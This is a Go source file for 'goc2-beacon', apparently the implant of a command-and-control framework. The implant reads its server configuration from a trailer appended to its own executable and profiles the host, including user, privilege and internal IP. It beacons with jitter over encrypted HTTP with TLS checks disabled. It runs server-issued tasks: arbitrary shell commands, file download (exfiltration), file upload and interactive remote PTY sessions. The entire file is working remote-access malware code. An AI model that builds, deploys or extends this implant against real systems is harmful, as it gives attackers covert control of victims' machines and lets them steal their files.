// goc2-beacon is the reference implant for goc2-server. It reads its connection
// configuration from the GOC2CFG1 trailer appended to the executable (or from
// GOC2_CFG_JSON), registers with the listener, polls for tasks and runs them.
package main

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"github.com/IMRNES/goc2/internal/crypto"
)

type config struct {
	Protocol string  `json:"protocol"`
	Server   string  `json:"server"`
	Listener string  `json:"listener"`
	Encoder  string  `json:"encoder"`
	Password string  `json:"password"`
	Interval int     `json:"interval"`
	Jitter   float64 `json:"jitter"`
}

func loadConfig() config {
	if js := os.Getenv("GOC2_CFG_JSON"); js != "" {
		var c config
		if json.Unmarshal([]byte(js), &c) == nil && c.Listener != "" {
			return c
		}
	}
	exe, err := os.Executable()
	if err != nil {
		exe = os.Args[0]
	}
	f, err := os.Open(exe)
	if err == nil {
		defer f.Close()
		st, err := f.Stat()
		if err == nil && st.Size() > 17 {
			tail := make([]byte, 17)
			if _, err := f.ReadAt(tail, st.Size()-17); err == nil && string(tail[4:]) == "GOC2CFG1" {
				n := int(binary.LittleEndian.Uint32(tail[:4]))
				if n > 0 && int64(n)+17 <= st.Size() {
					js := make([]byte, n)
					if _, err := f.ReadAt(js, st.Size()-17-int64(n)); err == nil {
						var c config
						if json.Unmarshal(js, &c) == nil {
							return c
						}
					}
				}
			}
		}
	}
	return config{}
}

func profile(clientID string, interval int, jitter float64) map[string]any {
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = os.Getenv("USERNAME")
	}
	osType := runtime.GOOS
	priv := "user"
	if osType != "windows" && os.Geteuid() == 0 {
		priv = "root"
	}
	ip := ""
	if c, err := netDial(); err == nil {
		ip = c
	}
	return map[string]any{
		"client_id": clientID, "hostname": host, "username": user, "os_type": osType,
		"os_version": osVersion(), "arch": runtime.GOARCH, "internal_ip": ip,
		"process_name": filepath.Base(os.Args[0]), "process_id": os.Getpid(),
		"privilege": priv, "interval": interval, "jitter": jitter,
	}
}

func osVersion() string {
	if runtime.GOOS == "linux" {
		if b, err := os.ReadFile("/proc/sys/kernel/osrelease"); err == nil {
			return strings.TrimSpace(string(b))
		}
	}
	return runtime.GOOS
}

func netDial() (string, error) {
	// A UDP connect picks the outbound interface without sending a packet.
	c, err := dialUDP("8.8.8.8:80")
	if err != nil {
		return "", err
	}
	return c, nil
}

type client struct {
	cfg      config
	http     *http.Client
	clientID string
	interval int
	jitter   float64
	pty      *ptyManager
}

func newClient(c config) *client {
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	return &client{cfg: c, http: &http.Client{Timeout: 30 * time.Second, Transport: tr},
		interval: c.Interval, jitter: c.Jitter, pty: newPtyManager()}
}

func (c *client) base() string {
	scheme := "http"
	if c.cfg.Protocol == "https" {
		scheme = "https"
	}
	return scheme + "://" + c.cfg.Server + "/api/v1/c2/e/" + c.cfg.Listener
}

func (c *client) post(path string, body []byte) ([]byte, error) {
	req, err := http.NewRequest("POST", c.base()+path, bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/octet-stream")
	resp, err := c.http.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	out, _ := io.ReadAll(io.LimitReader(resp.Body, 64<<20))
	if resp.StatusCode != 200 {
		return nil, &httpError{resp.StatusCode, string(out)}
	}
	return out, nil
}

type httpError struct {
	code int
	body string
}

func (e *httpError) Error() string { return e.body }

func (c *client) encrypt(v any) []byte {
	raw, _ := json.Marshal(v)
	out, _ := crypto.Encrypt(c.cfg.Encoder, c.cfg.Password, raw)
	return out
}

func (c *client) decrypt(body []byte) map[string]any {
	raw, err := crypto.Decrypt(c.cfg.Encoder, c.cfg.Password, body)
	if err != nil {
		return map[string]any{}
	}
	var m map[string]any
	_ = json.Unmarshal(raw, &m)
	if m == nil {
		m = map[string]any{}
	}
	return m
}

func (c *client) register() bool {
	body := c.encrypt(profile("", c.interval, c.jitter))
	resp, err := c.post("/register", body)
	if err != nil {
		return false
	}
	d := c.decrypt(resp)
	id, _ := d["client_id"].(string)
	if id == "" {
		return false
	}
	c.clientID = id
	if v, ok := d["interval"].(float64); ok && v > 0 {
		c.interval = int(v)
	}
	if v, ok := d["jitter"].(float64); ok {
		c.jitter = v
	}
	return true
}

func (c *client) loop() {
	for {
		time.Sleep(c.sleepTime())
		body := c.encrypt(map[string]any{"interval": c.interval, "jitter": c.jitter})
		resp, err := c.post("/beacon/"+c.clientID, body)
		if err != nil {
			time.Sleep(2 * time.Second)
			continue
		}
		d := c.decrypt(resp)
		tasks, _ := d["tasks"].([]any)
		for _, t := range tasks {
			tm, _ := t.(map[string]any)
			c.runTask(tm)
		}
	}
}

func (c *client) sleepTime() time.Duration {
	s := float64(c.interval) * (1 + c.jitter*(randFloat()*2-1))
	if s < 1 {
		s = 1
	}
	return time.Duration(s * float64(time.Second))
}

func (c *client) runTask(t map[string]any) {
	if t == nil {
		return
	}
	id, _ := t["id"].(string)
	typ, _ := t["type"].(string)
	args, _ := t["args"].(map[string]any)
	out := map[string]any{"task_id": id}
	switch typ {
	case "exec":
		cmd, _ := args["cmd"].(string)
		if cmd == "" {
			cmd, _ = args["command"].(string)
		}
		text, errMsg := runShell(cmd, 120*time.Second)
		out["output"] = text
		out["error"] = errMsg
	case "sleep":
		if v, ok := args["interval"].(float64); ok && v > 0 {
			c.interval = int(v)
		}
		if v, ok := args["jitter"].(float64); ok {
			c.jitter = v
		}
		out["output"] = "ok"
	case "upload":
		path, _ := args["path"].(string)
		data, _ := args["data"].(string)
		raw, err := base64.StdEncoding.DecodeString(data)
		if err != nil {
			out["error"] = "bad base64"
		} else if err := os.WriteFile(path, raw, 0o600); err != nil {
			out["error"] = err.Error()
		} else {
			out["output"] = "uploaded"
		}
	case "download":
		path, _ := args["path"].(string)
		raw, err := os.ReadFile(path)
		if err != nil {
			out["error"] = err.Error()
		} else {
			out["output"] = base64.StdEncoding.EncodeToString(raw)
		}
	case "exit":
		c.sendOutput(out)
		os.Exit(0)
	case "pty_attach":
		sid, _ := args["sid"].(string)
		cols, _ := args["cols"].(float64)
		rows, _ := args["rows"].(float64)
		c.pty.attach(c, sid, int(cols), int(rows))
		out["output"] = "attached"
	case "pty_input":
		sid, _ := args["sid"].(string)
		data, _ := args["data"].(string)
		c.pty.input(sid, data)
		out["output"] = "ok"
	case "pty_resize":
		sid, _ := args["sid"].(string)
		cols, _ := args["cols"].(float64)
		rows, _ := args["rows"].(float64)
		c.pty.resize(sid, int(cols), int(rows))
		out["output"] = "ok"
	case "pty_close":
		sid, _ := args["sid"].(string)
		c.pty.close(sid)
		out["output"] = "ok"
	default:
		out["error"] = "unknown task type: " + typ
	}
	c.sendOutput(out)
}

func (c *client) sendOutput(out map[string]any) {
	body := c.encrypt(out)
	_, _ = c.post("/output/"+c.clientID, body)
}

func runShell(cmd string, timeout time.Duration) (string, string) {
	if strings.TrimSpace(cmd) == "" {
		return "", "empty command"
	}
	var ex *exec.Cmd
	if runtime.GOOS == "windows" {
		ex = exec.Command("cmd.exe", "/C", cmd)
	} else {
		ex = exec.Command("/bin/sh", "-c", cmd)
	}
	done := make(chan struct{})
	var b bytes.Buffer
	ex.Stdout = &b
	ex.Stderr = &b
	if err := ex.Start(); err != nil {
		return "", err.Error()
	}
	go func() { _ = ex.Wait(); close(done) }()
	select {
	case <-done:
		return b.String(), ""
	case <-time.After(timeout):
		_ = ex.Process.Kill()
		return b.String(), "timeout"
	}
}

func randFloat() float64 {
	var b [8]byte
	_, _ = io.ReadFull(randReader(), b[:])
	v := binary.LittleEndian.Uint64(b[:])
	return float64(v>>11) / float64(1<<53)
}

func main() {
	cfg := loadConfig()
	if cfg.Listener == "" {
		return
	}
	c := newClient(cfg)
	backoff := time.Second
	for !c.register() {
		time.Sleep(backoff)
		if backoff < 30*time.Second {
			backoff *= 2
		}
	}
	c.loop()
}
